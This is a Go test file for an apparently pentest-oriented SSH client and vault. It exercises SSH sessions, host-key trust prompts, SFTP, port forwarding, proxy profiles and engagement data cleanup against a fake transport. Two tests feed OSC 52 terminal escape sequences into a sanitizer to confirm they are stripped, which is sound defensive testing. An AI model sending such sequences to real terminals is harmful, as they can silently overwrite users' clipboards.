package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"doubleagent/backend/core"
	"doubleagent/backend/data"
	"doubleagent/backend/serial"
	"doubleagent/backend/vault"
	"doubleagent/backend/winrm"
)

type fakeSshTransport struct {
	mu           sync.Mutex
	connCount    int
	stdinBuf     bytes.Buffer
	stdoutR      *io.PipeReader
	stdoutW      *io.PipeWriter
	lastResize   core.TerminalSize
	disconnected bool
}

func newFakeSshTransport() *fakeSshTransport {
	r, w := io.Pipe()
	return &fakeSshTransport{
		stdoutR: r,
		stdoutW: w,
	}
}

func (f *fakeSshTransport) Connect(_ context.Context, cfg core.SshSessionConfig) (string, error) {
	if cfg.OnFirstSeenKey != nil {
		trust, err := cfg.OnFirstSeenKey(core.HostKeyInfo{
			HostPattern: cfg.Address,
			Port:        cfg.Port,
			KeyType:     "ssh-ed25519",
			Fingerprint: "SHA256:testfingerprint123456",
		})
		if err != nil || !trust {
			return "", core.ErrHostKeyUntrusted
		}
	}
	f.mu.Lock()
	f.connCount++
	id := fmt.Sprintf("sess-%d", f.connCount)
	f.mu.Unlock()
	return id, nil
}

type nopCloserWriter struct {
	io.Writer
}

func (nopCloserWriter) Close() error { return nil }

func (f *fakeSshTransport) OpenShell(_ context.Context, _ string, size core.TerminalSize) (*core.SshShellStreams, error) {
	f.mu.Lock()
	f.lastResize = size
	f.mu.Unlock()
	return &core.SshShellStreams{
		Stdin:  nopCloserWriter{Writer: &f.stdinBuf},
		Stdout: f.stdoutR,
		Stderr: nil,
	}, nil
}

func (f *fakeSshTransport) OpenShellWithOptions(ctx context.Context, sessionID string, size core.TerminalSize, _ string, _ bool) (*core.SshShellStreams, error) {
	return f.OpenShell(ctx, sessionID, size)
}

func (f *fakeSshTransport) OpenSftp(_ context.Context, _ string) (core.SftpClient, error) {
	return &fakeSftpClient{}, nil
}

type fakeForwardTunnel struct {
	status core.ForwardTunnelStatus
	closed bool
}

func (f *fakeForwardTunnel) Close() error {
	f.closed = true
	f.status.Status = "closed"
	return nil
}

func (f *fakeForwardTunnel) GetStatus() core.ForwardTunnelStatus {
	return f.status
}

func (f *fakeSshTransport) StartForwardLocal(_ context.Context, sessionID string, ruleID string, bindAddr string, bindPort uint16, targetHost string, targetPort uint16) (core.ForwardTunnel, error) {
	return &fakeForwardTunnel{
		status: core.ForwardTunnelStatus{
			ID:          "tun-mock-local",
			RuleID:      ruleID,
			SessionID:   sessionID,
			Type:        core.ForwardLocal,
			BindAddress: bindAddr,
			BindPort:    bindPort,
			TargetHost:  targetHost,
			TargetPort:  targetPort,
			Status:      "active",
		},
	}, nil
}

func (f *fakeSshTransport) StartForwardRemote(_ context.Context, sessionID string, ruleID string, bindAddr string, bindPort uint16, targetHost string, targetPort uint16) (core.ForwardTunnel, error) {
	return &fakeForwardTunnel{
		status: core.ForwardTunnelStatus{
			ID:          "tun-mock-remote",
			RuleID:      ruleID,
			SessionID:   sessionID,
			Type:        core.ForwardRemote,
			BindAddress: bindAddr,
			BindPort:    bindPort,
			TargetHost:  targetHost,
			TargetPort:  targetPort,
			Status:      "active",
		},
	}, nil
}

func (f *fakeSshTransport) StartForwardDynamic(_ context.Context, sessionID string, ruleID string, bindAddr string, bindPort uint16) (core.ForwardTunnel, error) {
	return &fakeForwardTunnel{
		status: core.ForwardTunnelStatus{
			ID:          "tun-mock-dynamic",
			RuleID:      ruleID,
			SessionID:   sessionID,
			Type:        core.ForwardDynamic,
			BindAddress: bindAddr,
			BindPort:    bindPort,
			Status:      "active",
		},
	}, nil
}

type fakeSftpClient struct {
	modTime int64
}

func (f *fakeSftpClient) List(_ context.Context, path string) ([]core.FileItem, error) {
	mt := f.modTime
	if mt == 0 {
		mt = 1700000000
	}
	return []core.FileItem{
		{Name: "remote_file.txt", Path: path + "/remote_file.txt", Size: 42, IsDir: false, ModTime: mt, Permissions: "-rw-r--r--"},
	}, nil
}
func (f *fakeSftpClient) Stat(_ context.Context, path string) (core.FileItem, error) {
	mt := f.modTime
	if mt == 0 {
		mt = 1700000000
	}
	return core.FileItem{Name: "remote_file.txt", Path: path, Size: 42, IsDir: false, ModTime: mt, Permissions: "-rw-r--r--"}, nil
}
func (f *fakeSftpClient) Mkdir(_ context.Context, _ string) error { return nil }
func (f *fakeSftpClient) Remove(_ context.Context, _ string) error { return nil }
func (f *fakeSftpClient) Rename(_ context.Context, _, _ string) error { return nil }
func (f *fakeSftpClient) Upload(_ context.Context, _, _ string, onProgress func(int64, int64)) error {
	if onProgress != nil {
		onProgress(42, 42)
	}
	return nil
}
func (f *fakeSftpClient) Download(_ context.Context, _, localPath string, onProgress func(int64, int64)) error {
	_ = os.WriteFile(localPath, []byte("sample remote file content"), 0o600)
	if onProgress != nil {
		onProgress(42, 42)
	}
	return nil
}
func (f *fakeSftpClient) Close() error { return nil }

func (f *fakeSshTransport) ResizeShell(_ context.Context, _ string, size core.TerminalSize) error {
	f.mu.Lock()
	f.lastResize = size
	f.mu.Unlock()
	return nil
}

func (f *fakeSshTransport) Disconnect(_ context.Context, _ string) error {
	f.mu.Lock()
	f.disconnected = true
	f.mu.Unlock()
	_ = f.stdoutW.Close()
	return nil
}

func TestM0_0_AppHealthCheck(t *testing.T) {
	app := NewApp()
	status := app.HealthCheck()

	if status.Name != "DoubleAgent" {
		t.Fatalf("expected Name DoubleAgent, got %q", status.Name)
	}
	if status.Milestone != "M1-1" {
		t.Fatalf("expected Milestone M1-1, got %q", status.Milestone)
	}
	if !status.VaultLock {
		t.Fatal("expected VaultLock to be true on startup (F-03)")
	}
}

func TestS1_StripOSC52Sequences_F07(t *testing.T) {
	raw := []byte("hello \x1b]52;c;SGVsbG8=\x07world \x1b]52;c;dGVzdA==\x1b\\!")
	cleaned := StripOSC52Sequences(raw)
	if string(cleaned) != "hello world !" {
		t.Fatalf("expected OSC 52 sequences stripped, got %q", string(cleaned))
	}
}

func TestS1_AppTerminalFlowAndHostKeyTOFU_F06_F07(t *testing.T) {
	fake := newFakeSshTransport()
	dataCh := make(chan core.TerminalDataEvent, 8)
	promptCh := make(chan core.HostKeyInfo, 1)

	app := NewAppWithTransport(fake, nil, func(_ context.Context, eventName string, optionalData ...interface{}) {
		switch eventName {
		case "ssh:hostkey-prompt":
			if len(optionalData) > 0 {
				if info, ok := optionalData[0].(core.HostKeyInfo); ok {
					promptCh <- info
				}
			}
		case "terminal:data":
			if len(optionalData) > 0 {
				if ev, ok := optionalData[0].(core.TerminalDataEvent); ok {
					dataCh <- ev
				}
			}
		}
	})

	// Approve TOFU host key when prompted
	go func() {
		info := <-promptCh
		_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
	}()

	sessID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "10.0.0.5",
		Port:     22,
		Username: "root",
		Password: "secret",
		Size:     core.TerminalSize{Cols: 100, Rows: 30},
	})
	if err != nil {
		t.Fatalf("ConnectSSH failed: %v", err)
	}

	if err := app.WriteTerminal(sessID, "ls -la\n"); err != nil {
		t.Fatalf("WriteTerminal failed: %v", err)
	}
	if !strings.Contains(fake.stdinBuf.String(), "ls -la\n") {
		t.Fatalf("expected stdin to contain 'ls -la\\n', got %q", fake.stdinBuf.String())
	}

	// Stream output containing an OSC 52 sequence that must be stripped
	_, _ = fake.stdoutW.Write([]byte("total 0\r\n\x1b]52;c;cHduZWQ=\x07root@box:~# "))

	select {
	case ev := <-dataCh:
		if ev.SessionID != sessID {
			t.Fatalf("unexpected session id %q", ev.SessionID)
		}
		if ev.Data != "total 0\r\nroot@box:~# " {
			t.Fatalf("expected sanitized terminal output, got %q", ev.Data)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for terminal:data event")
	}

	if err := app.ResizeTerminal(sessID, 140, 45); err != nil {
		t.Fatalf("ResizeTerminal failed: %v", err)
	}

	if !app.CheckSessionAlive(sessID) {
		t.Fatalf("expected session %s to be alive before disconnect", sessID)
	}
	liveIDs := app.GetLiveSessionIDs()
	found := false
	for _, id := range liveIDs {
		if id == sessID {
			found = true
			break
		}
	}
	if !found {
		t.Fatalf("expected GetLiveSessionIDs to contain %s, got %v", sessID, liveIDs)
	}

	if err := app.DisconnectSession(sessID); err != nil {
		t.Fatalf("DisconnectSession failed: %v", err)
	}

	if app.CheckSessionAlive(sessID) {
		t.Fatalf("expected session %s to not be alive after disconnect", sessID)
	}
}

func TestApp_OpenTerminalWithOptions_F10(t *testing.T) {
	fake := newFakeSshTransport()
	var app *App
	app = NewAppWithTransport(fake, nil, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	sessID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "127.0.0.1",
		Port:     22,
		Username: "user",
		Password: "password",
		Size:     core.TerminalSize{Cols: 80, Rows: 24},
	})
	if err != nil {
		t.Fatalf("ConnectSSH failed: %v", err)
	}

	// Duplicate in default directory
	dupID, err := app.OpenTerminalWithOptions(sessID, core.TerminalSpawnOptions{
		Mode: "default",
		Size: core.TerminalSize{Cols: 100, Rows: 30},
	})
	if err != nil {
		t.Fatalf("OpenTerminalWithOptions default failed: %v", err)
	}
	if dupID == "" || dupID == sessID {
		t.Fatalf("unexpected new session ID: %s", dupID)
	}

	// Duplicate in current directory as root
	rootID, err := app.OpenTerminalWithOptions(sessID, core.TerminalSpawnOptions{
		Mode:       "root",
		WorkingDir: "/var/log",
		Size:       core.TerminalSize{Cols: 120, Rows: 34},
	})
	if err != nil {
		t.Fatalf("OpenTerminalWithOptions root failed: %v", err)
	}
	if rootID == "" || rootID == sessID || rootID == dupID {
		t.Fatalf("unexpected root session ID: %s", rootID)
	}

	_ = app.DisconnectSession(sessID)
	_ = app.DisconnectSession(dupID)
	_ = app.DisconnectSession(rootID)
}

func TestApp_ConnectSSH_KeyID_F04(t *testing.T) {
	fake := newFakeSshTransport()
	tmpVault := filepath.Join(t.TempDir(), "test_keyid.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	keySum, err := app.GenerateSSHKey("DevKey", "ed25519", "")
	if err != nil {
		t.Fatalf("GenerateSSHKey failed: %v", err)
	}

	sessID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "192.168.1.100",
		Port:     22,
		Username: "ops",
		KeyID:    keySum.ID,
		Size:     core.TerminalSize{Cols: 80, Rows: 24},
	})
	if err != nil {
		t.Fatalf("ConnectSSH with KeyID failed: %v", err)
	}
	if sessID == "" {
		t.Fatal("expected non-empty session ID")
	}

	_ = app.DisconnectSession(sessID)
}

func TestApp_ImportSSHKeyFromFile_AndPubSibling_F04(t *testing.T) {
	tmpDir := t.TempDir()
	store := vault.NewStore(vault.StoreOptions{FilePath: filepath.Join(tmpDir, "vault.da")})
	if err := store.Initialize(context.Background(), "MasterPass123!"); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}
	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, nil)

	// Generate a keypair via App and write its private + .pub files on disk
	genSum, err := app.GenerateSSHKey("disk-key", "ed25519", "")
	if err != nil {
		t.Fatalf("GenerateSSHKey: %v", err)
	}
	payload, err := store.GetPayload()
	if err != nil || len(payload.Keys) == 0 {
		t.Fatalf("GetPayload: %v (keys=%d)", err, len(payload.Keys))
	}
	gen := payload.Keys[0]
	privPath := filepath.Join(tmpDir, "id_ed25519")
	pubPath := privPath + ".pub"
	if err := os.WriteFile(privPath, []byte(gen.PrivateKey), 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(pubPath, []byte(genSum.PublicKey), 0644); err != nil {
		t.Fatal(err)
	}

	// Direct import from private key path
	imported, err := app.ImportSSHKeyFromFile("", privPath, "")
	if err != nil {
		t.Fatalf("ImportSSHKeyFromFile(privPath) failed: %v", err)
	}
	if imported.Fingerprint != gen.Fingerprint || imported.Label != "id_ed25519" {
		t.Fatalf("unexpected imported key summary: %+v", imported)
	}

	// Selecting the .pub sibling automatically resolves and imports the matching private key
	importedFromPub, err := app.ImportSSHKeyFromFile("AutoResolvedKey", pubPath, "")
	if err != nil {
		t.Fatalf("ImportSSHKeyFromFile(pubPath) failed: %v", err)
	}
	if importedFromPub.Fingerprint != gen.Fingerprint || importedFromPub.Label != "AutoResolvedKey" {
		t.Fatalf("unexpected auto-resolved key summary: %+v", importedFromPub)
	}
}

func TestApp_DeleteEngagement_DetachesHosts_F01_F36(t *testing.T) {
	tmpDir := t.TempDir()
	store := vault.NewStore(vault.StoreOptions{FilePath: filepath.Join(tmpDir, "vault.da")})
	if err := store.Initialize(context.Background(), "MasterPass123!"); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}
	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, nil)

	if err := app.SaveEngagement(core.Engagement{ID: "eng-del-1", Name: "TempEng"}); err != nil {
		t.Fatalf("SaveEngagement failed: %v", err)
	}
	if err := app.SaveHost(core.HostRecord{
		ID:           "host-eng-1",
		Label:        "TargetBox",
		Address:      "10.10.2.50",
		Port:         22,
		EngagementID: "eng-del-1",
	}); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	if err := app.DeleteEngagement("eng-del-1"); err != nil {
		t.Fatalf("DeleteEngagement failed: %v", err)
	}

	summary, err := app.GetVaultSummary()
	if err != nil {
		t.Fatalf("GetVaultSummary failed: %v", err)
	}
	if len(summary.Hosts) != 1 {
		t.Fatalf("expected detached host to remain in vault, got %d", len(summary.Hosts))
	}
	if summary.Hosts[0].EngagementID != "" {
		t.Fatalf("expected host engagementId to be cleared on DeleteEngagement, got %q", summary.Hosts[0].EngagementID)
	}
}

func TestApp_DeleteEngagement_CascadesEvidenceAndFindings_F18_F36(t *testing.T) {
	tmpDir := t.TempDir()
	store := vault.NewStore(vault.StoreOptions{FilePath: filepath.Join(tmpDir, "vault.da")})
	if err := store.Initialize(context.Background(), "MasterPass123!"); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}
	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, nil)

	if err := app.SaveEngagement(core.Engagement{ID: "eng-del", Name: "DeleteMe"}); err != nil {
		t.Fatalf("SaveEngagement(eng-del): %v", err)
	}
	if err := app.SaveEngagement(core.Engagement{ID: "eng-keep", Name: "KeepMe"}); err != nil {
		t.Fatalf("SaveEngagement(eng-keep): %v", err)
	}
	if err := app.SaveHost(core.HostRecord{ID: "h-del", Label: "HostDel", Address: "10.0.0.1", Port: 22, EngagementID: "eng-del"}); err != nil {
		t.Fatalf("SaveHost: %v", err)
	}
	for _, ev := range []core.EvidenceItem{
		{ID: "ev-del", EngagementID: "eng-del", Category: "Wireless", Title: "Del Ev", Type: core.EvidenceTypeText, Content: "x"},
		{ID: "ev-global", EngagementID: "", Category: "Wireless", Title: "Global Ev", Type: core.EvidenceTypeText, Content: "y"},
		{ID: "ev-keep", EngagementID: "eng-keep", Category: "Wireless", Title: "Keep Ev", Type: core.EvidenceTypeText, Content: "z"},
	} {
		if err := app.SaveEvidence(ev); err != nil {
			t.Fatalf("SaveEvidence(%s): %v", ev.ID, err)
		}
	}
	for _, f := range []core.FindingItem{
		{ID: "f-del", EngagementID: "eng-del", Category: "Web", Title: "Del Finding", Severity: "high"},
		{ID: "f-global", EngagementID: "", Category: "Web", Title: "Global Finding", Severity: "low"},
		{ID: "f-keep", EngagementID: "eng-keep", Category: "Web", Title: "Keep Finding", Severity: "medium"},
	} {
		if err := app.SaveFinding(f); err != nil {
			t.Fatalf("SaveFinding(%s): %v", f.ID, err)
		}
	}
	if _, err := app.SaveReportDraft(core.ReportDraft{ID: "draft-del", EngagementID: "eng-del", Title: "Draft"}); err != nil {
		t.Fatalf("SaveReportDraft: %v", err)
	}
	if _, err := app.SaveTimelineEntry(core.TimelineEntry{ID: "tl-del", EngagementID: "eng-del", Title: "TL", Kind: "note"}); err != nil {
		t.Fatalf("SaveTimelineEntry: %v", err)
	}
	if _, err := app.SaveCleanupItem(core.CleanupItem{ID: "cl-del", EngagementID: "eng-del", Description: "CL", Category: "file"}); err != nil {
		t.Fatalf("SaveCleanupItem: %v", err)
	}

	if err := app.DeleteEngagement("eng-del"); err != nil {
		t.Fatalf("DeleteEngagement: %v", err)
	}

	payload, err := store.GetPayload()
	if err != nil {
		t.Fatalf("GetPayload: %v", err)
	}
	if len(payload.Hosts) != 1 || payload.Hosts[0].EngagementID != "" {
		t.Fatalf("expected host detached, got %+v", payload.Hosts)
	}
	if len(payload.Evidence) != 2 {
		t.Fatalf("expected global+keep evidence preserved, got %+v", payload.Evidence)
	}
	if len(payload.Findings) != 2 {
		t.Fatalf("expected global+keep findings preserved, got %+v", payload.Findings)
	}
	if len(payload.ReportDrafts) != 0 || len(payload.CleanupItems) != 0 {
		t.Fatalf("expected drafts/cleanup purged, got drafts=%d cl=%d",
			len(payload.ReportDrafts), len(payload.CleanupItems))
	}
	for _, te := range payload.TimelineEntries {
		if te.EngagementID == "eng-del" {
			t.Fatalf("expected deleted engagement timeline entry purged, found %+v", te)
		}
	}
	if len(payload.TimelineEntries) != 1 || payload.TimelineEntries[0].EngagementID != "eng-keep" {
		t.Fatalf("expected only eng-keep auto-timeline entry preserved, got %+v", payload.TimelineEntries)
	}
}

func TestApp_DeleteHost_CleansOrphanedPortFindings_F01_F30(t *testing.T) {
	tmpDir := t.TempDir()
	store := vault.NewStore(vault.StoreOptions{FilePath: filepath.Join(tmpDir, "vault.da")})
	if err := store.Initialize(context.Background(), "MasterPass123!"); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}
	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, nil)

	if err := app.SaveHost(core.HostRecord{ID: "h-del-port", Label: "TempBox", Address: "10.0.0.99", Port: 22}); err != nil {
		t.Fatalf("SaveHost: %v", err)
	}
	if _, err := app.SavePortFinding(core.PortFinding{
		ID: "pf-del", HostID: "h-del-port", Port: 443, Protocol: "tcp", Service: "https", State: "open", Source: "manual",
	}); err != nil {
		t.Fatalf("SavePortFinding: %v", err)
	}
	if err := app.DeleteHost("h-del-port"); err != nil {
		t.Fatalf("DeleteHost: %v", err)
	}
	payload, err := store.GetPayload()
	if err != nil {
		t.Fatalf("GetPayload: %v", err)
	}
	if len(payload.Hosts) != 0 || len(payload.PortFindings) != 0 {
		t.Fatalf("expected host and its port findings removed, got hosts=%d ports=%d", len(payload.Hosts), len(payload.PortFindings))
	}
}

func TestApp_SftpOperations_F12(t *testing.T) {
	fake := newFakeSshTransport()
	var app *App
	app = NewAppWithTransport(fake, nil, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	// Test ListLocalDir with temp dir
	tmpDir, err := os.MkdirTemp("", "sftp_local_test_*")
	if err != nil {
		t.Fatalf("MkdirTemp failed: %v", err)
	}
	defer os.RemoveAll(tmpDir)

	testFilePath := filepath.Join(tmpDir, "hello.txt")
	if err := os.WriteFile(testFilePath, []byte("sftp test data"), 0644); err != nil {
		t.Fatalf("WriteFile failed: %v", err)
	}

	localItems, err := app.ListLocalDir(tmpDir)
	if err != nil {
		t.Fatalf("ListLocalDir failed: %v", err)
	}
	if len(localItems) != 1 || localItems[0].Name != "hello.txt" {
		t.Fatalf("unexpected local items: %+v", localItems)
	}

	// Connect SSH to test remote operations
	sessID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "127.0.0.1",
		Port:     22,
		Username: "user",
		Password: "password",
	})
	if err != nil {
		t.Fatalf("ConnectSSH failed: %v", err)
	}
	defer app.DisconnectSession(sessID)

	remoteItems, err := app.ListRemoteDir(sessID, "/remote/path")
	if err != nil {
		t.Fatalf("ListRemoteDir failed: %v", err)
	}
	if len(remoteItems) != 1 || remoteItems[0].Name != "remote_file.txt" {
		t.Fatalf("unexpected remote items: %+v", remoteItems)
	}

	if err := app.CreateRemoteDir(sessID, "/remote/path/newdir"); err != nil {
		t.Fatalf("CreateRemoteDir failed: %v", err)
	}

	if err := app.DeleteRemoteItem(sessID, "/remote/path/remote_file.txt"); err != nil {
		t.Fatalf("DeleteRemoteItem failed: %v", err)
	}

	// Test upload
	upTaskID, err := app.StartSftpUpload(sessID, testFilePath, "/remote/hello.txt")
	if err != nil {
		t.Fatalf("StartSftpUpload failed: %v", err)
	}
	if upTaskID == "" {
		t.Fatalf("expected non-empty upTaskID")
	}

	// Test download
	downDest := filepath.Join(tmpDir, "downloaded.txt")
	downTaskID, err := app.StartSftpDownload(sessID, "/remote/remote_file.txt", downDest)
	if err != nil {
		t.Fatalf("StartSftpDownload failed: %v", err)
	}
	if downTaskID == "" {
		t.Fatalf("expected non-empty downTaskID")
	}

	// Give goroutines a moment to register/run
	time.Sleep(50 * time.Millisecond)

	active := app.GetActiveTransfers()
	if len(active) < 2 {
		t.Fatalf("expected at least 2 active transfers, got %d", len(active))
	}

	// Cancel transfer test
	_ = app.CancelTransfer(upTaskID)
}

func TestApp_PortForwarding_F13(t *testing.T) {
	fake := newFakeSshTransport()
	tmpVault := filepath.Join(t.TempDir(), "test_forward.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	// 1. Save forward rules (-L, -R, -D)
	localRule := core.ForwardRule{
		ID:          "rule-loc-1",
		Label:       "Web Forward",
		Type:        core.ForwardLocal,
		BindAddress: "127.0.0.1",
		BindPort:    8080,
		TargetHost:  "10.0.0.5",
		TargetPort:  80,
		AutoStart:   true,
		HostID:      "host-test-1",
	}
	if err := app.SaveForwardRule(localRule); err != nil {
		t.Fatalf("SaveForwardRule local failed: %v", err)
	}

	remoteRule := core.ForwardRule{
		ID:          "rule-rem-1",
		Label:       "Remote Reverse",
		Type:        core.ForwardRemote,
		BindAddress: "0.0.0.0",
		BindPort:    2222,
		TargetHost:  "127.0.0.1",
		TargetPort:  22,
		AutoStart:   false,
	}
	if err := app.SaveForwardRule(remoteRule); err != nil {
		t.Fatalf("SaveForwardRule remote failed: %v", err)
	}

	socksRule := core.ForwardRule{
		ID:          "rule-socks-1",
		Label:       "SOCKS5 Proxy",
		Type:        core.ForwardDynamic,
		BindAddress: "127.0.0.1",
		BindPort:    1080,
		AutoStart:   false,
	}
	if err := app.SaveForwardRule(socksRule); err != nil {
		t.Fatalf("SaveForwardRule socks failed: %v", err)
	}

	// 2. List rules
	rules, err := app.ListForwardRules()
	if err != nil {
		t.Fatalf("ListForwardRules failed: %v", err)
	}
	if len(rules) != 3 {
		t.Fatalf("expected 3 rules, got %d", len(rules))
	}

	// 3. Connect SSH session
	sessID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "127.0.0.1",
		Port:     22,
		Username: "user",
		Password: "password",
	})
	if err != nil {
		t.Fatalf("ConnectSSH failed: %v", err)
	}
	defer app.DisconnectSession(sessID)

	// 4. Start tunnel for local rule
	tunID, err := app.StartForwardTunnel(sessID, "rule-loc-1")
	if err != nil {
		t.Fatalf("StartForwardTunnel failed: %v", err)
	}
	if tunID == "" {
		t.Fatal("expected non-empty tunnel ID")
	}

	// 5. Verify active tunnels
	active := app.GetActiveTunnels()
	if len(active) != 1 || active[0].Type != core.ForwardLocal || active[0].Status != "active" {
		t.Fatalf("unexpected active tunnels: %+v", active)
	}

	// 6. Stop tunnel
	if err := app.StopForwardTunnel(tunID); err != nil {
		t.Fatalf("StopForwardTunnel failed: %v", err)
	}
	activeAfterStop := app.GetActiveTunnels()
	if len(activeAfterStop) != 0 {
		t.Fatalf("expected 0 active tunnels, got %d", len(activeAfterStop))
	}

	// 7. Delete rule
	if err := app.DeleteForwardRule("rule-rem-1"); err != nil {
		t.Fatalf("DeleteForwardRule failed: %v", err)
	}
	rulesAfterDel, _ := app.ListForwardRules()
	if len(rulesAfterDel) != 2 {
		t.Fatalf("expected 2 rules after deletion, got %d", len(rulesAfterDel))
	}
}

func TestApp_ProxyProfiles_F14(t *testing.T) {
	fake := newFakeSshTransport()
	tmpVault := filepath.Join(t.TempDir(), "test_proxy.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	// 1. Create a Bastion Host and a Target Host in the vault
	bastionHost := core.HostRecord{
		ID:      "host-bastion",
		Label:   "Bastion Jumphost",
		Address: "bastion.corp.net",
		Port:    2222,
	}
	if err := app.SaveHost(bastionHost); err != nil {
		t.Fatalf("SaveHost bastion failed: %v", err)
	}

	// 2. Create Proxy Profiles (Jump and SOCKS5)
	jumpProf := core.ProxyProfile{
		ID:          "prof-jump-1",
		Name:        "Corp Bastion Jump",
		Type:        core.ProxyTypeJump,
		JumpHostIDs: []string{"host-bastion"},
	}
	if err := app.SaveProxyProfile(jumpProf); err != nil {
		t.Fatalf("SaveProxyProfile jump failed: %v", err)
	}

	socksProf := core.ProxyProfile{
		ID:            "prof-socks-1",
		Name:          "Local SOCKS5 Proxy",
		Type:          core.ProxyTypeSocks5,
		SocksAddress:  "127.0.0.1:1080",
		SocksUsername: "proxyuser",
		SocksPassword: "supersecretproxypass",
	}
	if err := app.SaveProxyProfile(socksProf); err != nil {
		t.Fatalf("SaveProxyProfile socks failed: %v", err)
	}

	// 3. Verify ListProxyProfiles masks secrets and reports HasPassword
	profs, err := app.ListProxyProfiles()
	if err != nil {
		t.Fatalf("ListProxyProfiles failed: %v", err)
	}
	if len(profs) != 2 {
		t.Fatalf("expected 2 proxy profiles, got %d", len(profs))
	}

	var foundSocks *core.ProxyProfileSummary
	for i := range profs {
		if profs[i].ID == "prof-socks-1" {
			foundSocks = &profs[i]
			break
		}
	}
	if foundSocks == nil {
		t.Fatal("prof-socks-1 not found in summary")
	}
	if !foundSocks.HasPassword {
		t.Error("expected HasPassword to be true for socks profile")
	}

	// 4. Update profile without password and verify password is preserved
	updateProf := core.ProxyProfile{
		ID:            "prof-socks-1",
		Name:          "Renamed SOCKS5",
		Type:          core.ProxyTypeSocks5,
		SocksAddress:  "127.0.0.1:1081",
		SocksUsername: "proxyuser",
		SocksPassword: "", // empty, should preserve existing
	}
	if err := app.SaveProxyProfile(updateProf); err != nil {
		t.Fatalf("SaveProxyProfile update failed: %v", err)
	}

	rawPayload, err := app.vaultStore.GetPayload()
	if err != nil {
		t.Fatalf("GetPayload failed: %v", err)
	}
	for _, p := range rawPayload.ProxyProfiles {
		if p.ID == "prof-socks-1" {
			if p.SocksPassword != "supersecretproxypass" {
				t.Fatalf("expected preserved password 'supersecretproxypass', got %q", p.SocksPassword)
			}
			if p.SocksAddress != "127.0.0.1:1081" {
				t.Fatalf("expected updated address '127.0.0.1:1081', got %q", p.SocksAddress)
			}
		}
	}

	// 5. Test ExportProxychainsConfig
	cfgText, err := app.ExportProxychainsConfig()
	if err != nil {
		t.Fatalf("ExportProxychainsConfig failed: %v", err)
	}
	if !strings.Contains(cfgText, "strict_chain") || !strings.Contains(cfgText, "127.0.0.1") || !strings.Contains(cfgText, "1081") || !strings.Contains(cfgText, "proxyuser") {
		t.Errorf("unexpected proxychains config:\n%s", cfgText)
	}

	// 6. Target host associated with Jump Profile
	targetHost := core.HostRecord{
		ID:             "host-internal-app",
		Label:          "Internal Application",
		Address:        "10.0.0.50",
		Port:           22,
		ProxyProfileID: "prof-jump-1",
	}
	if err := app.SaveHost(targetHost); err != nil {
		t.Fatalf("SaveHost target failed: %v", err)
	}

	// Verify ConnectSavedHost builds config with JumpChain
	sessID, err := app.ConnectSavedHost("host-internal-app", core.TerminalSize{Cols: 80, Rows: 24})
	if err != nil {
		t.Fatalf("ConnectSavedHost with jump profile failed: %v", err)
	}
	if sessID == "" {
		t.Fatal("expected non-empty session ID")
	}
	_ = app.DisconnectSession(sessID)

	// 7. Delete proxy profile and verify host reference cleared
	if err := app.DeleteProxyProfile("prof-jump-1"); err != nil {
		t.Fatalf("DeleteProxyProfile failed: %v", err)
	}
	summary, _ := app.GetVaultSummary()
	for _, h := range summary.Hosts {
		if h.ID == "host-internal-app" {
			if h.ProxyProfileID != "" {
				t.Errorf("expected cleared ProxyProfileID on target host, got %q", h.ProxyProfileID)
			}
		}
	}
}

